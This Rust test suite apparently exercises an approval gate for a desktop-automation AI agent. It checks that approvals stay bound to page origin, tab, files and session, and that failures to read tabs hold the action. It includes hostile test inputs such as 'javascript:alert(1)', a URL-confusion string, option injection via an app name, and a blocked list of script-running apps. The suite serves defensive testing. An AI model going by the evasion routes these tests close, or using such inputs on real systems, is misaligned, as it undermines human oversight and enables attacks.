    let n = e.take_approval_notice().unwrap();
    assert!(n.summary.contains("Quarterly report"), "the live title: {}", n.summary);
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    e.platform.edit_windows(|w| { w[0] = FakeWindow::new("Payroll").at(0, 0, 400, 300); });
    assert_eq!(e.act("App", &close).unwrap_err(), ErrorCode::ApprovalRequired, "the same id is another window now");
    assert!(e.take_approval_notice().unwrap().summary.contains("Payroll"));
}

// ---- a tab that was still loading, or that a script moves later

struct Slow { inner: FakePlatform, tabs: std::cell::RefCell<Vec<TabInfo>>, listed: std::cell::Cell<u32>, fail: std::cell::Cell<Option<ErrorCode>>, navigates_to: std::cell::RefCell<Option<String>> }
impl Platform for Slow {
    fn tree(&self, app: &str) -> Result<Node, ErrorCode> { self.inner.tree(app) }
    fn act(&self, app: &str, a: &Action) -> Result<Outcome, ErrorCode> {
        let r = self.inner.act(app, a);
        // an action in the page that sends the tab somewhere else
        if let Some(url) = self.navigates_to.borrow_mut().take() { if let Some(t) = self.tabs.borrow_mut().first_mut() { t.url = Some(url); } }
        r
    }
    fn capability(&self, req: &Capability) -> Result<CapResult, ErrorCode> {
        match req {
            Capability::Browser { op: BrowserOp::OpenTab { url }, .. } => {
                let t = TabInfo { id: 7, title: Some("loading".into()), url: Some(url.clone()), active: false, owner: Some(TabOwner::Created), loading: true, current: false };
                *self.tabs.borrow_mut() = vec![t.clone()];
                Ok(CapResult::Tab(t))
            }
            Capability::Browser { op: BrowserOp::Tabs, .. } => {
                self.listed.set(self.listed.get() + 1);
                if let Some(e) = self.fail.get() { return Err(e); }
                Ok(CapResult::Tabs { tabs: self.tabs.borrow().clone() })
            }
            other => self.inner.capability(other),
        }
    }
}

fn slow() -> Slow { Slow { inner: mail(), tabs: Default::default(), listed: Default::default(), fail: Default::default(), navigates_to: Default::default() } }

#[test]
fn a_tab_that_finishes_loading_on_an_asked_about_site_holds_every_action_until_the_host_is_approved() {
    // mutation check: drop `tab_guard` and the action in the tab goes straight through
    let p = slow();
    let mut e = Engine::new(p, asks(AskRules { sites: vec!["bank.example".into()], ..Default::default() })).with_approver(true).with_tab_cache_ms(0);
    let open = Capability::Browser { app: "App".into(), op: BrowserOp::OpenTab { url: "https://short.example/".into() } };
    assert!(matches!(e.capability(&open), Ok(CapResult::Tab(t)) if t.loading), "still loading: nothing known yet, so it is let through");
    e.act("App", &click("0.1")).expect("the tab is on short.example: nothing to ask");
    // the page's script sends the tab to the bank after the check
    e.platform.tabs.borrow_mut()[0].url = Some("https://login.bank.example/".into());
    assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalRequired);
    let n = e.take_approval_notice().unwrap();
    assert!(n.summary.contains("login.bank.example") && n.summary.contains("tab 7"), "{}", n.summary);
    let log_of = |e: &Engine<Slow>| e.platform.inner.tree("App").unwrap().find("AXTextArea", Some("Log")).unwrap().value.clone().unwrap_or_default();
    assert_eq!(log_of(&e), "saved;", "the action in the bank tab did not run");
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    e.act("App", &click("0.1")).expect("approved");
    e.act("App", &click("0.1")).expect("and not asked about again for that host");
    // with nobody to ask: refused
    let p = slow();
    let mut lone = Engine::new(p, asks(AskRules { sites: vec!["bank.example".into()], ..Default::default() })).with_tab_cache_ms(0);
    *lone.platform.tabs.borrow_mut() = vec![TabInfo { id: 7, title: None, url: Some("https://bank.example/".into()), active: false, owner: Some(TabOwner::Adopted), loading: false, current: false }];
    assert_eq!(lone.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalDenied);
    // a tab the person has open that the agent did not take over is none of this gate's business
    lone.platform.tabs.borrow_mut()[0].owner = None;
    assert!(lone.act("App", &click("0.1")).is_ok());
}

// ---- misc

#[test]
fn a_retry_that_names_a_denied_approval_after_its_window_says_it_lapsed_and_a_retry_without_one_asks_again() {
    let (mut e, clock) = engine(ask_app());
    let id = park(&mut e, &append("hi"));
    e.decide_approval(&id, false, "approver-1").unwrap();
    e.set_approval_id(Some(id.clone()));
    assert_eq!(e.act("App", &append("hi")).unwrap_err(), ErrorCode::ApprovalDenied, "inside the window: denied, with or without the id");
    clock.advance(121_000);
    e.set_approval_id(Some(id));
    assert_eq!(e.act("App", &append("hi")).unwrap_err(), ErrorCode::ApprovalExpired, "after it, the id names something that has lapsed");
    assert_eq!(e.act("App", &append("hi")).unwrap_err(), ErrorCode::ApprovalRequired);
}

#[test]
fn a_single_key_is_shown_as_the_key_unless_a_password_field_is_on_screen() {
    let k = |k: &str| approvals::describe_for_person("App", &Action::Key(k.into()), &approvals::Ctx::default());
    assert!(k("q").contains("single key \"q\"") && k("cmd+q").contains("the key \"cmd+q\""), "{} / {}", k("q"), k("cmd+q"));
    let hidden = approvals::describe_for_person("App", &Action::Key("q".into()), &approvals::Ctx { secret: true, ..Default::default() });
    assert!(!hidden.contains("\"q\"") && hidden.contains("password"), "{hidden}");
    // what the engine decides: a secure field in the app's last read
    let mut t = Node::new("", "AXApplication").with_children(vec![Node::new("", "AXWindow").with_children(vec![Node::new("", "AXSecureTextField").with_title("Password")])]);
    t.assign_ids();
    let mut e = Engine::new(FakePlatform::with_tree("App", t), ask_app()).with_approver(true);
    e.tree("App").unwrap();
    park_any(&mut e, &Action::Key("p".into()));
    assert!(!e.approvals_list(None, false)[0].summary.contains("\"p\""));
    let (mut plain, _) = engine(ask_app());
    plain.tree("App").unwrap();
    park_any(&mut plain, &Action::Key("p".into()));
    assert!(plain.approvals_list(None, false)[0].summary.contains("\"p\""));
}

#[test]
fn a_long_app_name_shows_its_start_and_its_length() {
    let name = format!("Mail{}", "x".repeat(300));
    let s = approvals::describe_for_person(&name, &Action::Launch { activate: false }, &approvals::Ctx::default());
    assert!(s.contains("\"Mail") && s.contains(&format!("{} characters in all", name.chars().count())) && s.len() < 300, "{s}");
}

// ---- zoom and quit_app

#[test]
fn quit_app_and_zoom_meet_the_ask_gate_like_every_other_action_and_capability() {
    let (mut e, _) = engine(asks(AskRules { actions: vec!["quit_app".into(), "zoom".into()], ..Default::default() }));
    assert_eq!(e.act("App", &Action::Quit).unwrap_err(), ErrorCode::ApprovalRequired);
    let n = e.take_approval_notice().unwrap();
    assert!(n.summary.contains("ask App to quit") && n.summary.contains("unsaved work"), "{}", n.summary);
    assert!(!e.platform.has_quit(), "nothing was quit");
    assert_eq!(e.plan("App", &Action::Quit).unwrap().verdict, PlanVerdict::WouldAsk, "a dry run says so");
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    e.act("App", &Action::Quit).unwrap();
    assert!(e.platform.has_quit());
    let z = Capability::Zoom { app: "App".into(), x: 0.0, y: 0.0, w: 50.0, h: 50.0, max_side: None };
    assert_eq!(e.capability(&z).unwrap_err(), ErrorCode::ApprovalRequired);
    let n = e.take_approval_notice().unwrap();
    assert!(n.summary.contains("close-up picture") && n.summary.contains("App"), "{}", n.summary);
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    assert!(!matches!(e.capability(&z), Err(ErrorCode::ApprovalRequired)));
    // an `ask` on the APP holds quitting in it, but a picture is a read: only a rule that names `zoom` holds it
    let (mut e, _) = engine(ask_app());
    assert_eq!(e.act("App", &Action::Quit).unwrap_err(), ErrorCode::ApprovalRequired);
    assert!(!matches!(e.capability(&z), Err(ErrorCode::ApprovalRequired)));
}

// ================================================================ third round

fn bank_page(url: &str) -> Node {
    let mut t = Node::new("", "AXApplication").with_title("App").with_children(vec![Node::new("", "AXWebArea").with_title("Checkout").with_value(url).with_children(vec![Node::new("", "AXButton").with_title("Pay")])]);
    t.assign_ids();
    t
}

#[test]
fn the_same_button_on_another_page_is_another_action() {
    // mutation check: leave the page's origin out of the binding and an approval for page A presses page B's button
    let mut e = Engine::new(FakePlatform::with_tree("App", bank_page("https://bank.example/pay?x=1")), ask_app()).with_approver(true);
    e.tree("App").unwrap();
    let id = park(&mut e, &click("0.0"));
    assert!(e.approvals_list(None, false)[0].summary.contains("on the page https://bank.example") && !e.approvals_list(None, false)[0].summary.contains("x=1"), "{}", e.approvals_list(None, false)[0].summary);
    e.decide_approval(&id, true, "approver-1").unwrap();
    // the tab is somewhere else now, with the same path, role and title below it, and the agent has not read again
    e.platform.edit_tree(|t| { t.find_by_id_mut("0").unwrap().value = Some("https://evil.example/pay".into()); });
    assert_eq!(e.act("App", &click("0.0")).unwrap_err(), ErrorCode::ApprovalDenied);
    assert!(e.take_detail().unwrap().contains("no longer what was approved"));
    // the agent reads again: the person is asked about the page that is there, and told whose it is
    e.tree("App").unwrap();
    assert_eq!(e.act("App", &click("0.0")).unwrap_err(), ErrorCode::ApprovalRequired);
    assert!(e.take_approval_notice().unwrap().summary.contains("on the page https://evil.example"));
}

#[test]
fn the_same_page_at_another_path_or_title_is_still_the_page_that_was_approved() {
    let mut e = Engine::new(FakePlatform::with_tree("App", bank_page("https://bank.example/pay")), ask_app()).with_approver(true);
    e.tree("App").unwrap();
    let id = park(&mut e, &click("0.0"));
    e.decide_approval(&id, true, "approver-1").unwrap();
    e.platform.edit_tree(|t| { let w = t.find_by_id_mut("0").unwrap(); w.value = Some("https://bank.example/confirm#top".into()); w.title = "Confirm (2)".into(); });
    e.act("App", &click("0.0")).expect("the origin is what is bound, not the path or the title");
}

fn menus() -> Node {
    let mut t = Node::new("", "AXApplication").with_children(vec![Node::new("", "AXWindow").with_children(vec![
        Node::new("", "AXMenu").with_title("File").with_children(vec![Node::new("", "AXMenuItem").with_title("Save"), Node::new("", "AXMenuItem").with_title("Close")]),
        Node::new("", "AXButton").with_title("Go"),
    ])]);
    t.assign_ids();
    t
}

#[test]
fn an_element_that_is_in_no_read_is_refused_and_not_parked_under_a_name_every_such_element_shares() {
    // mutation check: bind a missing element to a placeholder again and this parks a request
    let mut e = Engine::new(FakePlatform::with_tree("App", menus()), ask_app()).with_approver(true);
    e.tree("App").unwrap();
    assert_eq!(e.act("App", &click("0.9.9")).unwrap_err(), ErrorCode::NotFound);
    assert!(e.take_detail().unwrap().contains("not in anything deskhand can read"));
    assert!(pending(&mut e).is_empty() && e.metrics.approvals_requested == 0, "nothing was parked");
}

#[test]
fn an_element_only_the_full_view_has_and_an_agent_that_read_the_full_tree_both_complete_after_approval() {
    // the menu item is only in the full view (the compact one closes menus); the agent read the compact one
    let mut e = Engine::new(FakePlatform::with_tree("App", menus()), ask_app()).with_approver(true);
    e.tree_view("App", false).unwrap();
    let id = park_named(&mut e, "App", &click("0.0.1"));
    assert!(e.approvals_list(None, false)[0].summary.contains("AXMenuItem \"Close\""), "{}", e.approvals_list(None, false)[0].summary);
    e.decide_approval(&id, true, "approver-1").unwrap();
    e.act("App", &click("0.0.1")).expect("approved, and bound in the same view on both sides");
    // and an agent that read the FULL tree, acting on a button that the compact view also has
    let mut e = Engine::new(FakePlatform::with_tree("App", menus()), ask_app()).with_approver(true);
    e.tree("App").unwrap();
    let id = park_named(&mut e, "App", &click("0.1"));
    e.decide_approval(&id, true, "approver-1").unwrap();
    e.act("App", &click("0.1")).expect("a full read and a compact view describe the same button");
    assert_eq!(e.metrics.approvals_used, 1);
}

#[test]
fn a_healed_action_completes_after_approval_with_menus_in_the_tree() {
    let mut e = Engine::new(FakePlatform::with_tree("App", menus()), ask_app()).with_approver(true).with_self_heal(true);
    e.tree_view("App", false).unwrap();
    // a button is inserted before the menu: every id moves by one
    e.platform.edit_tree(|t| { t.find_by_id_mut("0").unwrap().children.insert(0, Node::new("", "AXButton").with_title("New")); t.assign_ids(); });
    let id = park_named(&mut e, "App", &click("0.1")); // the agent means Go, which is at 0.2 now
    assert!(e.approvals_list(None, false)[0].summary.contains("[0.2] AXButton \"Go\""), "{}", e.approvals_list(None, false)[0].summary);
    e.decide_approval(&id, true, "approver-1").unwrap();
    e.act("App", &click("0.1")).expect("the healed action is the one that was approved");
}

// ---- the tab guard fails closed

#[test]
fn the_tab_guard_holds_the_action_when_the_tabs_cannot_be_listed_or_read() {
    let rules = || asks(AskRules { sites: vec!["bank.example".into()], ..Default::default() });
    let tab = |url: Option<&str>| TabInfo { id: 7, title: None, url: url.map(String::from), active: false, owner: Some(TabOwner::Created), loading: false, current: false };
    // listing fails or times out: held, and nothing runs
    for code in [ErrorCode::Unavailable, ErrorCode::Timeout] {
        let p = slow();
        p.fail.set(Some(code));
        let mut e = Engine::new(p, rules()).with_approver(true).with_tab_cache_ms(0);
        assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalDenied, "{code}");
        assert!(e.take_detail().unwrap().contains("could not be listed"));
        assert_eq!(e.platform.inner.tree("App").unwrap().find("AXTextArea", Some("Log")).unwrap().value.clone().unwrap_or_default(), "");
    }
    // not a browser at all: none of this gate's business
    let p = slow();
    p.fail.set(Some(ErrorCode::Unsupported));
    assert!(Engine::new(p, rules()).with_approver(true).with_tab_cache_ms(0).act("App", &click("0.1")).is_ok());
    // a hidden address and an unreadable one are asked about, like an address on the list
    for t in [tab(None), tab(Some("javascript:alert(1)"))] {
        let p = slow();
        *p.tabs.borrow_mut() = vec![t];
        let mut e = Engine::new(p, rules()).with_approver(true).with_tab_cache_ms(0);
        assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalRequired);
        assert!(e.take_approval_notice().unwrap().summary.contains("tab 7"));
    }
    // no site rules, no listing at all
    let p = slow();
    p.fail.set(Some(ErrorCode::Unavailable));
    assert!(Engine::new(p, Policy::deny(vec![])).act("App", &click("0.1")).is_ok());
}

#[test]
fn only_a_failed_tab_listing_is_reused_and_a_good_one_never_outlives_an_action() {
    // mutation check: reuse a good listing and the action that moved the tab is not noticed
    let clock = ManualClock::new(1_000_000);
    let p = slow();
    *p.tabs.borrow_mut() = vec![TabInfo { id: 7, title: None, url: Some("https://short.example/".into()), active: false, owner: Some(TabOwner::Created), loading: false, current: false }];
    let mut e = Engine::new(p, asks(AskRules { sites: vec!["bank.example".into()], ..Default::default() })).with_clock(Box::new(clock.clone())).with_approver(true);
    e.act("App", &click("0.1")).unwrap();
    e.act("App", &click("0.1")).unwrap();
    assert_eq!(e.platform.listed.get(), 2, "a listing that worked is not reused");
    // the PoC: an action sends the tab to the bank, and the next action comes straight after, inside the second
    *e.platform.navigates_to.borrow_mut() = Some("https://login.bank.example/".into());
    e.act("App", &click("0.1")).expect("this action ran on a tab that was not on the bank yet");
    assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalRequired, "the next one is held: the listing from before the action was not reused");
    // a failure IS reused for a second (a cooldown), and then tried again
    let p = slow();
    p.fail.set(Some(ErrorCode::Timeout));
    let mut e = Engine::new(p, asks(AskRules { sites: vec!["bank.example".into()], ..Default::default() })).with_clock(Box::new(clock.clone())).with_approver(true);
    for _ in 0..3 { assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalDenied); }
    assert_eq!(e.platform.listed.get(), 1, "the browser was asked once, not three times");
    clock.advance(1_500);
    assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalDenied);
    assert_eq!(e.platform.listed.get(), 2);
    let _ = e.capability(&Capability::Browser { app: "App".into(), op: BrowserOp::OpenTab { url: "https://short.example/x".into() } });
    e.platform.fail.set(None);
    assert!(e.act("App", &click("0.1")).is_ok(), "opening a tab cleared the cooldown");
}

#[test]
fn a_hidden_or_unreadable_tab_address_is_asked_about_every_time_and_one_approval_never_covers_another_tab() {
    // mutation check: remember the placeholder as a host and the second tab walks in on the first one's approval
    let mk = |id: i64, url: Option<&str>| TabInfo { id, title: None, url: url.map(String::from), active: false, owner: Some(TabOwner::Created), loading: false, current: false };
    let p = slow();
    *p.tabs.borrow_mut() = vec![mk(7, None)];
    let mut e = Engine::new(p, asks(AskRules { sites: vec!["bank.example".into()], ..Default::default() })).with_approver(true).with_tab_cache_ms(0);
    let n = { assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalRequired); e.take_approval_notice().unwrap() };
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    e.act("App", &click("0.1")).expect("approved for this tab and this address");
    assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalRequired, "a placeholder is never remembered: asked every time");
    // another hidden tab is another request
    let n7 = e.take_approval_notice().unwrap();
    e.decide_approval(&n7.id, true, "approver-1").unwrap();
    *e.platform.tabs.borrow_mut() = vec![mk(8, None)];
    assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalRequired, "tab 8 is not covered by an approval for tab 7");
    assert!(e.take_approval_notice().unwrap().summary.contains("tab 8"));
    // two unreadable addresses are two requests as well
    let hash = |url: &str| { let p = slow(); *p.tabs.borrow_mut() = vec![mk(7, Some(url))]; let mut e = Engine::new(p, asks(AskRules { sites: vec!["bank.example".into()], ..Default::default() })).with_approver(true).with_tab_cache_ms(0); assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalRequired); e.take_approval_notice().unwrap().id };
    assert_ne!(hash("javascript:alert(1)"), hash("javascript:alert(2)"));
}

#[test]
fn pages_are_bound_by_their_parsed_origin_and_a_page_with_no_readable_address_is_never_a_shared_name() {
    let origin = |url: Option<&str>, id: &str, title: &str| { let mut n = Node::new(id, "AXWebArea").with_title(title); n.value = url.map(String::from); approvals::page_origin(&n) };
    // two different pages the engine cannot read are two different bindings
    assert_ne!(origin(Some("javascript:alert(1)"), "0", "a"), origin(Some("javascript:alert(2)"), "0", "a"));
    assert_ne!(origin(None, "0", "[blocked by site policy]"), origin(None, "1", "[blocked by site policy]"));
    assert_ne!(origin(Some("data:text/html,one"), "0", "t"), origin(Some("data:text/html,two"), "0", "t"));
    // scheme and port are part of it; the path, the query and a default port are not
    assert_ne!(origin(Some("https://h.example/"), "0", "t"), origin(Some("http://h.example/"), "0", "t"));
    assert_ne!(origin(Some("https://h.example/"), "0", "t"), origin(Some("https://h.example:8443/"), "0", "t"));
    assert_ne!(origin(Some("https://h.example:8443/"), "0", "t"), origin(Some("https://h.example:9443/"), "0", "t"));
    assert_eq!(origin(Some("https://h.example/a?x=1"), "0", "t"), origin(Some("https://H.example:443/b#f"), "0", "t"));
    // no truncation: two long hosts that share their first 80 characters are different
    let (a, b) = (format!("https://{}a.example/", "x".repeat(90)), format!("https://{}b.example/", "x".repeat(90)));
    assert_ne!(origin(Some(&a), "0", "t"), origin(Some(&b), "0", "t"));
}
#[test]
fn a_host_that_was_let_in_is_let_in_for_an_approvals_time_and_for_that_session_only() {
    // mutation check: keep hosts for good and the second half fails
    let clock = ManualClock::new(1_000_000);
    let p = slow();
    *p.tabs.borrow_mut() = vec![TabInfo { id: 7, title: None, url: Some("https://login.bank.example/".into()), active: false, owner: Some(TabOwner::Created), loading: false, current: false }];
    let mut e = Engine::new(p, asks(AskRules { sites: vec!["bank.example".into()], ..Default::default() })).with_clock(Box::new(clock.clone())).with_approver(true).with_tab_cache_ms(0);
    e.set_actor("agent-1");
    let n = { assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalRequired); e.take_approval_notice().unwrap() };
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    e.act("App", &click("0.1")).unwrap();
    e.act("App", &click("0.1")).expect("let in");
    clock.advance(121_000);
    assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalRequired, "the host was let in for an approval's time, not for good");
    let n = e.take_approval_notice().unwrap();
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    e.act("App", &click("0.1")).unwrap();
    e.forget_actor("agent-1");
    e.set_actor("agent-1");
    assert_eq!(e.act("App", &click("0.1")).unwrap_err(), ErrorCode::ApprovalRequired, "a session that ended takes its hosts with it");
}

/// A backend whose compact view leaves out rows the full one has (ids stay the same), as a real one that skips rows scrolled out of view does.
struct Pruned(FakePlatform);
impl Platform for Pruned {
    fn tree(&self, app: &str) -> Result<Node, ErrorCode> { self.0.tree(app) }
    fn tree_view(&self, app: &str, menus: bool) -> Result<Node, ErrorCode> {
        let mut t = self.0.tree_view(app, menus)?;
        if !menus { t.find_by_id_mut("0").unwrap().children.retain(|c| !c.title.starts_with("hidden")); }
        Ok(t)
    }
    fn act(&self, app: &str, a: &Action) -> Result<Outcome, ErrorCode> { self.0.act(app, a) }
}

#[test]
fn an_agent_that_read_the_full_tree_and_a_backend_whose_compact_view_skips_rows_still_agree_on_the_element() {
    // mutation check: read the live app compact whatever the agent read, and the sibling places differ and the approval is refused
    let mut t = Node::new("", "AXApplication").with_children(vec![Node::new("", "AXWindow").with_children(vec![
        Node::new("", "AXRow").with_title("hidden 0"), Node::new("", "AXRow").with_title("hidden 1"), Node::new("", "AXRow").with_title("Visible"),
    ])]);
    t.assign_ids();
    for agent_reads_full in [true, false] {
        let mut e = Engine::new(Pruned(FakePlatform::with_tree("App", t.clone())), ask_app()).with_approver(true);
        if agent_reads_full { e.tree("App").unwrap(); } else { e.tree_view("App", false).unwrap(); }
        assert_eq!(e.act("App", &click("0.2")).unwrap_err(), ErrorCode::ApprovalRequired);
        let n = e.take_approval_notice().unwrap();
        e.decide_approval(&n.id, true, "approver-1").unwrap();
        e.act("App", &click("0.2")).unwrap_or_else(|c| panic!("(agent read full: {agent_reads_full}) {c}: {:?}", e.take_detail()));
    }
}

#[test]
fn a_saturated_session_is_refused_quit_app_even_when_a_rule_would_ask_and_nothing_is_parked() {
    // the protection against quitting the app that runs the agent comes BEFORE the ask gate: an approval cannot lift it
    let (mut e, _) = engine(asks(AskRules { actions: vec!["quit_app".into()], apps: vec!["App".into()], ..Default::default() }));
    e.set_actor_host_saturated(true);
    let err = e.act("App", &Action::Quit).unwrap_err();
    assert_ne!(err, ErrorCode::ApprovalRequired, "refused, not held for a person to wave through");
    assert!(e.take_detail().unwrap().contains("host_chain_saturated"));
    assert!(pending(&mut e).is_empty() && e.metrics.approvals_requested == 0, "no request was parked");
    assert!(!e.platform.has_quit());
    // without the saturation, the same engine asks
    e.set_actor_host_saturated(false);
    assert_eq!(e.act("App", &Action::Quit).unwrap_err(), ErrorCode::ApprovalRequired);
}

/// A browser whose current tab is on the page in `.1` (title, then address); anything else is refused.
struct OnPage(FakePlatform, std::cell::RefCell<(String, String)>);
impl Platform for OnPage {
    fn tree(&self, app: &str) -> Result<Node, ErrorCode> { self.0.tree(app) }
    fn act(&self, app: &str, a: &Action) -> Result<Outcome, ErrorCode> { self.0.act(app, a) }
    fn capability(&self, req: &Capability) -> Result<CapResult, ErrorCode> {
        match req {
            Capability::Browser { op: BrowserOp::Tabs, .. } => { let (t, u) = self.1.borrow().clone(); Ok(CapResult::Tabs { tabs: vec![TabInfo { id: 3, title: Some(t), url: Some(u), active: false, owner: Some(TabOwner::Created), loading: false, current: true }] }) }
            _ => Err(ErrorCode::Unsupported),
        }
    }
}

#[test]
fn an_upload_is_asked_about_with_the_full_paths_and_the_approval_is_bound_to_the_files_and_the_page() {
    let upload = |paths: &[&str]| Capability::Browser { app: "App".into(), op: BrowserOp::UploadFile { id: "0.1".into(), paths: paths.iter().map(|p| p.to_string()).collect() } };
    let page = |t: &str, u: &str| std::cell::RefCell::new((t.to_string(), u.to_string()));
    let mut e = Engine::new(OnPage(mail(), page("Apply", "https://jobs.example/apply?token=SECRET")), asks(AskRules { actions: vec!["browser_upload_file".into()], ..Default::default() })).with_approver(true);
    let a = upload(&["/srv/up/cv.pdf"]);
    assert_eq!(e.capability(&a).unwrap_err(), ErrorCode::ApprovalRequired);
    let n = e.take_approval_notice().unwrap();
    assert!(n.summary.contains("/srv/up/cv.pdf") && n.summary.contains("may read them or send them") && n.summary.contains("Apply") && n.summary.contains("jobs.example") && !n.summary.contains("SECRET"), "{}", n.summary);
    e.decide_approval(&n.id, true, "approver-1").unwrap();
    assert_ne!(e.capability(&a).unwrap_err(), ErrorCode::ApprovalRequired, "the files that were approved, on the page they were approved for, go through (to the platform, which refuses here)");
    assert_eq!(e.capability(&upload(&["/srv/up/other.pdf"])).unwrap_err(), ErrorCode::ApprovalRequired, "another file is a new question");
    *e.platform.1.borrow_mut() = ("Apply".into(), "https://evil.example/apply".into());
    assert_eq!(e.capability(&a).unwrap_err(), ErrorCode::ApprovalRequired, "the same file for another page is a new question");
    assert!(e.take_approval_notice().unwrap().summary.contains("evil.example"));
    // the audit line names files, not folders
    let line = a.describe();
    assert!(line.contains("cv.pdf") && !line.contains("/srv"), "{line}");
}

// ---- open_resource

/// A desktop that opens what it is given and says which app the system would use. Records every request that reaches it.
struct Opens { inner: FakePlatform, seen: std::cell::RefCell<Vec<Capability>>, opener: Option<&'static str> }
impl Platform for Opens {
    fn tree(&self, app: &str) -> Result<Node, ErrorCode> { self.inner.tree(app) }
    fn act(&self, app: &str, a: &Action) -> Result<Outcome, ErrorCode> { self.inner.act(app, a) }
    fn capability(&self, req: &Capability) -> Result<CapResult, ErrorCode> {
        self.seen.borrow_mut().push(req.clone());
        Ok(CapResult::Done { summary: "opened".into(), verified: false })
    }
    fn default_opener(&self, _argument: &str) -> Option<String> { self.opener.map(String::from) }
}
fn opens(policy: Policy, opener: Option<&'static str>) -> Engine<Opens> { Engine::new(Opens { inner: mail(), seen: Default::default(), opener }, policy).with_approver(true) }
fn open(resource: &str, app: Option<&str>) -> Capability { Capability::OpenResource { resource: resource.into(), app: app.map(String::from), activate: false } }
fn dir() -> std::path::PathBuf {
    let d = std::env::temp_dir().join(format!("deskhand-open-{}-{:?}", std::process::id(), std::thread::current().id()).replace([' ', '(', ')'], ""));
    std::fs::create_dir_all(&d).unwrap();
    d
}

#[test]
fn a_resource_is_judged_before_the_system_is_asked_and_what_is_handed_over_is_the_resolved_one() {
    let d = dir();
    let note = d.join("n.txt");
    std::fs::write(&note, "x").unwrap();
    let mut e = opens(Policy::deny(vec![]), Some("TextEdit"));
    // a file URL becomes the path, a web address stays as it is
    // (a file URL is spelled `file:///path`; on Windows a drive path has no such spelling here, so the plain path is given)
    let given = if cfg!(windows) { note.display().to_string() } else { format!("file://{}", note.display()) };
    e.capability(&open(&given, None)).unwrap();
    e.capability(&open(" https://a.test/p?q=1 ", Some(" Safari "))).unwrap();
    let seen = e.platform.seen.borrow().clone();
    // what is opened is the place the path really is (a link swapped in afterwards leads nowhere new)
    // (compared as places, not spellings: Windows writes the same file as `C:\..\RUNNER~1\..` or `\\?\C:\..\runneradmin\..`)
    let Capability::OpenResource { resource: handed, app: None, activate: false } = &seen[0] else { panic!("{:?}", seen[0]) };
    assert_eq!(std::fs::canonicalize(handed).unwrap(), std::fs::canonicalize(&note).unwrap());
    assert!(std::path::Path::new(handed).is_absolute());
    assert_eq!(seen[1], Capability::OpenResource { resource: "https://a.test/p?q=1".into(), app: Some("Safari".into()), activate: false });
    drop(seen);
    // what is not an address or a path that is there never reaches the system
    for bad in ["javascript:alert(1)", "relative/x", "https://a.test\\@evil.test/", "", "file:///nothing/here/at/all"] {
        let code = e.capability(&open(bad, None)).unwrap_err();
        assert!(matches!(code, ErrorCode::InvalidInput | ErrorCode::NotFound), "{bad}: {code:?}");
    }
    assert_eq!(e.capability(&open("https://a.test/", Some("--help"))).unwrap_err(), ErrorCode::InvalidInput, "an app name is never an option");
    assert_eq!(e.platform.seen.borrow().len(), 2);
    std::fs::remove_dir_all(&d).ok();
}

#[test]
fn the_app_that_opens_it_is_judged_by_the_policy_named_or_not() {
    let mut e = opens(Policy::allow_only(vec!["TextEdit".into()]), Some("Safari"));
    assert_eq!(e.capability(&open("https://a.test/", Some("Safari"))).unwrap_err(), ErrorCode::PolicyBlocked, "a named app the policy does not list");
    assert_eq!(e.capability(&open("https://a.test/", None)).unwrap_err(), ErrorCode::PolicyBlocked, "the default app is Safari");
    assert!(e.capability(&open("https://a.test/", Some("TextEdit"))).is_ok());
    // a policy that lists apps cannot be kept by guessing which app the system would use
    let mut e = opens(Policy::allow_only(vec!["Safari".into()]), None);
    assert_eq!(e.capability(&open("https://a.test/", None)).unwrap_err(), ErrorCode::PolicyBlocked);
    assert!(e.take_detail().unwrap_or_default().contains("name the app"));
    assert!(e.capability(&open("https://a.test/", Some("Safari"))).is_ok());
    // a deny list cannot be kept by guessing either; with no rule at all there is nothing to guess against
    let mut e = opens(Policy::deny(vec!["Mail".into()]), None);
    assert_eq!(e.capability(&open("https://a.test/", None)).unwrap_err(), ErrorCode::PolicyBlocked);
    assert!(e.capability(&open("https://a.test/", Some("Safari"))).is_ok());
    let mut e = opens(Policy::deny(vec![]), None);
    assert!(e.capability(&open("https://a.test/", None)).is_ok());
    let mut e = opens(Policy::deny(vec!["Safari".into()]), Some("Safari"));
    assert_eq!(e.capability(&open("https://a.test/", None)).unwrap_err(), ErrorCode::PolicyBlocked, "the denied default app");
}

#[test]
fn a_program_is_never_started_through_the_default_app() {
    let d = dir();
    let (script, text, app) = (d.join("run.sh"), d.join("notes.txt"), d.join("Tool.app"));
    std::fs::write(&script, "#!/bin/sh\n").unwrap();
    std::fs::write(&text, "x").unwrap();
    std::fs::create_dir_all(&app).unwrap();
    let mut e = opens(Policy::deny(vec![]), Some("TextEdit"));
    for p in [&script, &app] { assert_eq!(e.capability(&open(&p.to_string_lossy(), None)).unwrap_err(), ErrorCode::PolicyBlocked, "{p:?}"); }
    assert!(e.capability(&open(&text.to_string_lossy(), None)).is_ok());
    // named, an app that shows it opens it as it would any argument, and the app policy decided
    assert!(e.capability(&open(&script.to_string_lossy(), Some("TextEdit"))).is_ok());
    assert!(e.capability(&open(&app.to_string_lossy(), Some("TextEdit"))).is_ok());
    // an app that runs what it is given makes it a program started, and the Finder does for a program (not for a plain file)
    for runner in ["Terminal", "terminal.app", "iTerm2", "Script Editor"] {
        for p in [&script, &text] { assert_eq!(e.capability(&open(&p.to_string_lossy(), Some(runner))).unwrap_err(), ErrorCode::PolicyBlocked, "{runner} {p:?}"); }
    }
